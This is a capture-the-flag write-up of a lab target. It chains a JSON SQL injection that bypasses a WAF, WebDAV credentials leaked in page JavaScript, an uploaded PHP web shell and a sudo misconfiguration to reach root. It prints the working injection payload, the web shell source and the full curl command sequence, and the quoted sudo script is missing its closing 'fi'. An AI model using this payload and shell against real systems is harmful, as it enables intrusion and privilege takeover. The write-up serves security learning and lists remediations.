# CODEBY CTF — WebDAV → RCE → root

![Platform](https://img.shields.io/badge/platform-CODEBY%20CTF-blue)
![Category](https://img.shields.io/badge/category-web%20%2F%20linux-orange)
![Difficulty](https://img.shields.io/badge/difficulty-medium-yellow)
![Result](https://img.shields.io/badge/result-solved-brightgreen)

**🇬🇧 English · 🇷🇺 [Русский](README.ru.md)**

> 📬 **More writeups:** [Roundcube 1.6.10 — CVE-2025-49113 → root](roundcube-cve-2025-49113/README.md)

> **TL;DR** — A SQL injection in a JSON API bypassed the WAF and gave access to
> the admin panel. The panel leaked WebDAV credentials in client-side
> JavaScript. Via WebDAV I uploaded a `.php` file and got RCE as `www-data`.
> The first flag part was in `/home`, the second in `/root`, which I reached
> through `sudo NOPASSWD` on a script that runs `bash -c "$TASK"` as root.

| | |
|---|---|
| **Target** | `192.168.2.222` (local lab) |
| **Services** | HTTP/80 (Apache 2.4.66 Debian, PHP 8.2.30) |
| **Stack** | PHP + SQLite, Apache WebDAV, Docker (Linux 6.1) |
| **Vectors** | SQLi (JSON) → WebDAV upload → RCE → sudo privesc |
| **Result** | `www-data` + `root` |
| **Flag** | `CODEBY{js0n_sql1_t0_put_rc3_4nd_r00t}` |
| **Date** | 2026-12-11 |

> ⚠️ **Scope**: this work was performed against a local training lab I have
> access to. All actions stayed within the CTF scope. Only run the script from
> this repository against targets you have explicit written permission to test.

---

## Contents

- [Attack chain](#attack-chain)
- [1. Recon](#1-recon)
- [2. SQL injection and WAF bypass](#2-sql-injection-and-waf-bypass)
- [3. WebDAV credential leak](#3-webdav-credential-leak)
- [4. WebDAV → PHP upload → RCE](#4-webdav--php-upload--rce)
- [5. First flag part](#5-first-flag-part)
- [6. Privilege escalation → root](#6-privilege-escalation--root)
- [7. Flag](#7-flag)
- [Timeline](#timeline)
- [Root causes and remediation](#root-causes-and-remediation)
- [Reproduction](#reproduction)
- [Skills](#skills)

---

## Attack chain

```mermaid
flowchart LR
    A[Recon<br/>80/tcp] --> B[SQLi in /api/login.php<br/>password = ' OR '1'='1]
    B --> C[Admin panel<br/>/admin.php]
    C --> D[WebDAV creds<br/>from client-side JS]
    D --> E[WebDAV PUT<br/>cmd.php]
    E --> F[RCE as www-data]
    F --> G[/home/first_part.txt]
    F --> H[sudo -l<br/>NOPASSWD maint-chroot]
    H --> I[bash -c as root<br/>/root/last_part.txt]
    G --> J[CODEBY{...}]
    I --> J
```

---

## 1. Recon

The host responds to ping; a port scan showed a single open port — **80/tcp**.

```bash
# Quick availability check
ping -n 1 192.168.2.222
```

Web server headers:

```http
HTTP/1.1 200 OK
Server: Apache/2.4.66 (Debian)
X-Powered-By: PHP/8.2.30
Set-Cookie: PHPSESSID=...; path=/
Content-Type: text/html; charset=UTF-8
```

The landing page is a login form. `assets/app.js` shows that login is sent as
**JSON** to `/api/login.php` and redirects to `/admin.php` on success:

```js
const res = await fetch("/api/login.php", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ username, password })
});
if (data.ok) location.href = data.redirect || "/admin.php";
```

Quick structure check:

| Path | Response |
|---|---|
| `/` | 200 (login form) |
| `/admin.php` | 302 → `/` (session required) |
| `/api/login.php` | GET → 400 |
| `/assets/app.js` | 200 |
| `/.git/HEAD`, `/robots.txt` | 404 |

---

## 2. SQL injection and WAF bypass

### 2.1. API behaviour

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin"}' \
  http://192.168.2.222/api/login.php
# {"ok":false,"error":"Wrong credentials"}
```

A WAF sits in front of the handler and validates each field separately. I mapped
the filter:

| Input (`username`, password `x`) | Response |
|---|---|
| `admin'` | **403** `WAF: username` |
| `admin--` | 401 |
| `admin/*x*/` | **403** `WAF: username` |
| `admin union` | **403** `WAF: username` |
| `admin or` | **403** `WAF: username` |
| `admin;x` | **403** `WAF: username` |
| `admin(` / `admin)` / `` admin` `` | **403** `WAF: username` |
| `admin#`, `admin%` | **403** `WAF: username` |
| `admin_`, `admin ` | 401 |

Types are validated strictly — no "type juggling":

```json
{"username": true, "password": "x"}      → 400 {"error":"Invalid types"}
{"username": ["admin"], "password": "x"} → 400 {"error":"Invalid types"}
{"username": "", "password": ""}         → 400 {"error":"Empty fields"}
```

### 2.2. The gap

The WAF filtered **comments** in the `password` field but allowed tautologies:

| `password` | Result |
|---|---|
| `' OR '1'='1` | **200 OK** ✅ |
| `x' OR '1'='1` | **200 OK** ✅ |
| `'--` | 403 `WAF: password` |
| `x'-- -` | 403 `WAF: password` |
| `" OR 1=1-- -` | 403 `WAF: password` |

Working request:

```bash
curl -i -c cookies.txt -X POST -H 'Content-Type: application/json' \
  --data-binary '{"username":"admin","password":"'"'"' OR '"'"'1'"'"'='"'"'1"}' \
  http://192.168.2.222/api/login.php
```

```http
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=...; path=/
Content-Type: application/json; charset=utf-8

{"ok":true,"redirect":"\/admin.php"}
```

Why it worked: the `admin` user exists, and the injection in `password` closes
the string and turns the check into a tautology. The WAF inspected `username`
strictly but only caught `--`/`/*` in `password`, so `' OR '1'='1` slipped
through. A classic case of protecting only one parameter.

The session is authenticated — `/admin.php` now returns 200.

---

## 3. WebDAV credential leak

In the admin panel HTML the secrets were substituted **client-side**:

```html
<div class="k">User:</div>
<div class="v"><code>%%DAV_USERNAME%%</code></div>
<div class="k">Password:</div>
<div class="v"><code>%%DAV_PASSWORD%%</code></div>

<script>
  const u = "hacker";
  const p = "hackerlab161";
  document.body.innerHTML = document.body.innerHTML
    .replaceAll('%%DAV_USERNAME%%', u)
    .replaceAll('%%DAV_PASSWORD%%', p);
</script>
```

In other words, the "confidential" data reached the browser in clear text.
WebDAV credentials obtained: **`hacker` / `hackerlab161`**, plus a link to
`/dav/`.

> Takeaway: putting secrets into JS/HTML is not protection. Data must stay on
> the server, and access to it must be enforced on the server.

---

## 4. WebDAV → PHP upload → RCE

### 4.1. Enumeration

```bash
curl -s -u hacker:hackerlab161 -X PROPFIND -H "Depth: 1" \
  http://192.168.2.222/dav/
```

```http
HTTP/1.1 207 Multi-Status
```

Collections: `uploads/`, `test/`, `testmove/`, `home/`, `remote_folder/`.
`OPTIONS` showed the allowed methods:

```http
Allow: OPTIONS,GET,HEAD,POST,DELETE,TRACE,PROPFIND,PROPPATCH,COPY,MOVE,LOCK,UNLOCK
```

`PUT` is allowed — checking write access:

```bash
printf 'hello from ctf' > t.txt
curl -s -u hacker:hackerlab161 -T t.txt http://192.168.2.222/dav/test/t.txt
# 201 Created
```

### 4.2. PHP executes inside the WebDAV directory

Uploading a test file:

```php
<?php echo "PHPOK|".php_uname()."|".get_current_user()."|".getcwd(); ?>
```

```bash
curl -s -u hacker:hackerlab161 -T x.php http://192.168.2.222/dav/test/x.php
curl -s -u hacker:hackerlab161 http://192.168.2.222/dav/test/x.php
```

```text
PHPOK|Linux 86148b3a11d0 6.1.0-52-cloud-amd64 ... x86_64|www-data|/var/www/dav/test
```

The WebDAV directory is a `DocumentRoot` with the PHP handler enabled. File
upload becomes **RCE as `www-data`**.

### 4.3. Web shell

A minimal shell (command in the `c` parameter):

```php
<?php $c=$_REQUEST["c"]??"id"; echo "### ".$c."\n"; echo shell_exec($c." 2>&1"); ?>
```

```bash
curl -s -u hacker:hackerlab161 -T cmd.php http://192.168.2.222/dav/test/cmd.php
curl -s -u hacker:hackerlab161 -G --data-urlencode 'c=id; hostname; uname -a' \
  http://192.168.2.222/dav/test/cmd.php
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
86148b3a11d0
Linux 86148b3a11d0 6.1.0-52-cloud-amd64 #1 SMP PREEMPT_DYNAMIC ...
```

### 4.4. Lab quirk: auto-cleanup

`/entrypoint.sh` (mode `777`, readable from the web shell) contained a loop:

```bash
(
  while true; do
    find /var/www/dav -type f -print -delete 2>/dev/null || true
    sleep 20
  done
) &
```

All **files** under `/var/www/dav` are deleted every 20 seconds (directories
stay). So either re-upload the shell before each command or stay within the
20-second window. It doesn't block the attack, just adds a "race".

---

## 5. First flag part

```bash
curl -s -u hacker:hackerlab161 -G \
  --data-urlencode 'c=cat /home/first_part.txt' \
  http://192.168.2.222/dav/test/cmd.php
```

```text
CODEBY{js0n_sql1_t0_put_rc3_
```

I also read the SQLite database (`/var/www/html/data/app.db`) — passwords are
stored **in plaintext**:

```sql
INSERT INTO users VALUES(1,'admin','fjkdfjnfifkll','admin');
INSERT INTO users VALUES(2,'user','user','user');
```

(Not needed for the solve — access was already obtained via SQLi — but it is a
separate finding about secret storage.)

---

## 6. Privilege escalation → root

Checking sudo:

```bash
sudo -n -l
```

```text
User www-data may run the following commands on 86148b3a11d0:
    (root) NOPASSWD: /usr/local/bin/maint-chroot
```

The `/usr/local/bin/maint-chroot` script:

```bash
#!/bin/bash
set -e
ROOTDIR="/var/maintenance/rootfs"
mkdir -p "$ROOTDIR"
TASK=""
while [ $# -gt 0 ]; do
  case "$1" in
    --task)
      shift
      TASK="${1:-}"
      ;;
    *) ;;
  esac
  shift || true
done
echo "[maint] maintenance rootfs: $ROOTDIR"
echo "[maint] running task..."
if [ -z "$TASK" ]; then
  echo "[maint] no task provided"
  exit 0
bash -c "$TASK"      # ← runs as root
```

The script is launched via `sudo` as root and passes an arbitrary string to
`bash -c`. In practice, the `NOPASSWD` rule grants **root command execution**:

```bash
sudo -n /usr/local/bin/maint-chroot --task "id; ls -la /root; cat /root/last_part.txt"
```

```text
[maint] maintenance rootfs: /var/maintenance/rootfs
[maint] running task...
uid=0(root) gid=0(root) groups=0(root)
-rw------- 1 root root 10 Feb 12 2026 last_part.txt
4nd_r00t}
```

---

## 7. Flag

Concatenating the parts:

```text
CODEBY{js0n_sql1_t0_put_rc3_ + 4nd_r00t}
```

```text
CODEBY{js0n_sql1_t0_put_rc3_4nd_r00t}
```

The full chain:

```text
JSON SQLi (WAF bypass) → admin session → WebDAV creds leaked from JS
→ PUT .php into WebDAV → RCE www-data → sudo maint-chroot → root
```

---

## Timeline

| Time (UTC) | Action | Result |
|---|---|---|
| 15:24:37 | First request to `/` | Apache/PHP, login form |
| 15:24:53 | Path enumeration | `/admin.php` → 302, `/api/login.php` |
| 15:24:58 | `admin:admin` | 401 |
| 15:25:0x | WAF fuzzing | 403 on quotes/keywords in `username` |
| 15:25:2x | `password = ' OR '1'='1` | **200, session** |
| 15:25:5x | `/admin.php` | WebDAV creds in JS |
| 15:25:59 | `PROPFIND /dav/` | 207, collections |
| 15:26:35 | `PUT t.txt` | 201 |
| 15:26:45 | `PUT x.php` + GET | **RCE `www-data`** |
| 15:26:5x | `cat /home/first_part.txt` | Part 1 |
| 15:27:0x | `sudo -n -l` | `NOPASSWD maint-chroot` |
| 15:27:1x | `--task "cat /root/last_part.txt"` | **root, part 2** |

---

## Root causes and remediation

| # | Vulnerability | Fix |
|---|---|---|
| 1 | SQL injection in `/api/login.php` | Prepared statements only (PDO/parameterisation). A WAF is no substitute for secure code |
| 2 | Inconsistent WAF | Filter **all** parameters equally; more importantly, don't rely on blacklists |
| 3 | Secrets in client-side JS | Never ship passwords in HTML/JS. Keep secrets in a secret manager, enforce access server-side |
| 4 | WebDAV directory served by the web server with PHP | Move `/dav` outside the DocumentRoot or to a separate vhost; `php_admin_flag engine off`; deny `PUT`/`MOVE`/`COPY` externally; `FilesMatch \.php$ → Require all denied` |
| 5 | `sudo NOPASSWD` on a script with `bash -c "$TASK"` | Remove arbitrary `bash -c`; allowlist tasks; fixed arguments; run as a dedicated unprivileged user; tightly scoped `sudoers` args |
| 6 | Plaintext passwords in the DB | Argon2id/bcrypt + salt; migrate secrets |
| 7 | World-writable web root (`/var/www/html` 1777, files 666) | `root:www-data`, `644/755`, no write access to code |
| 8 | Root `find ... -delete` auto-cleanup | Avoid unsafe patterns; absolute `find` paths with `-xdev`; run as unprivileged user |
| 9 | No upload monitoring | FIM on the web root, alerts on new `.php` files, WAF logs, `sudo` audit |

### What a SOC would notice

- A spike of `403 WAF` on the `password` field followed by a `200` login — a
  bypass attempt.
- `PUT` of files with a `.php` extension into a WebDAV directory.
- New files in the upload directory and their immediate execution.
- `sudo maint-chroot` invoked by the `www-data` user (an anomaly).
- `/root/*` reads and `id` as root coming from a web process.

---

## Reproduction

A full automated PoC is in [`exploit.sh`](./exploit.sh).

```bash
chmod +x exploit.sh
./exploit.sh http://192.168.2.222
```

The script does exactly what is described above: SQLi → admin panel → WebDAV →
RCE → `sudo` → both flag parts. Only `curl` and `bash` are required.

Manual minimum:

```bash
# 1) log in via SQLi
curl -s -c c.txt -X POST -H 'Content-Type: application/json' \
  --data-binary '{"username":"admin","password":"'"'"' OR '"'"'1'"'"'='"'"'1"}' \
  http://192.168.2.222/api/login.php

# 2) WebDAV creds
curl -s -b c.txt http://192.168.2.222/admin.php | grep -E 'const [up] ='

# 3) upload the shell
curl -s -u hacker:hackerlab161 -T cmd.php \
  http://192.168.2.222/dav/test/cmd.php

# 4) RCE + flag
curl -s -u hacker:hackerlab161 -G --data-urlencode 'c=id' \
  http://192.168.2.222/dav/test/cmd.php
curl -s -u hacker:hackerlab161 -G --data-urlencode 'c=cat /home/first_part.txt' \
  http://192.168.2.222/dav/test/cmd.php
curl -s -u hacker:hackerlab161 -G \
  --data-urlencode 'c=sudo -n /usr/local/bin/maint-chroot --task "cat /root/last_part.txt"' \
  http://192.168.2.222/dav/test/cmd.php
```

---

## Skills

`Web recon` · `Burp/curl` · `WAF fingerprinting` · `SQL injection (JSON)` ·
`WebDAV (PROPFIND/PUT)` · `PHP upload → RCE` · `Linux post-exploitation` ·
`sudo misconfiguration` · `privesc` · `reporting`

---

## Cleanup

After solving, the uploaded files (`cmd.php`, `x.php`, `t.txt`) were removed from
the target; the lab was left in its original state. Nothing was installed or
downloaded on the **host** machine — only built-in `curl.exe`/PowerShell were
used, and all work was done over the network.

---

<sub>Writeup prepared for a portfolio. Author: Beshe. Educational use only,
for authorised testing only.</sub>
